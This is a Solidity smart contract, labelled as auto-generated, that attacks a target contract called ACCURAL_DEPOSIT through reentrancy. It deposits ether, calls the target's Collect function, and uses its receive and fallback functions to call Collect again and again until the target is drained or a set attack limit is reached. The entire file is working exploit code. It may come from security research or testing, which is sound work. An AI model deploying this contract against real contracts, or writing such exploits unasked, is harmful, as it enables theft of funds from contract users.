// SPDX-License-Identifier: MIT
// Auto-generated Attacker for ACCURAL_DEPOSIT
// Pattern: standard
pragma solidity ^0.8.20;

interface IACCURAL_DEPOSIT {
    function Deposit() external payable;
    function Collect(uint256 amount) external;
    function SetLogFile(address _log) external;
    function balances(address) external view returns (uint256);
}

contract ACCURAL_DEPOSIT_Attacker {
    IACCURAL_DEPOSIT public target;
    uint256 public attackAmount;
    uint256 public attackCount;
    uint256 public maxAttacks;

    constructor(address _target, uint256 _maxAttacks) {
        target = IACCURAL_DEPOSIT(_target);
        maxAttacks = _maxAttacks;
    }

    function deposit() external {
        uint256 amount = address(this).balance;
        require(amount > 0, "no ether to deposit");
        attackAmount = amount;
        attackCount = 0;
        target.Deposit{value: amount}();
    }

    function triggerAttack() external {
        target.Collect(attackAmount);
    }

    function attack() external payable {
        attackAmount = msg.value;
        attackCount = 0;
        target.Deposit{value: msg.value}();
        target.Collect(attackAmount);
    }

    receive() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }

    fallback() external payable {
        attackCount++;
        if (address(target).balance >= attackAmount && attackCount < maxAttacks) {
            target.Collect(attackAmount);
        }
    }
}
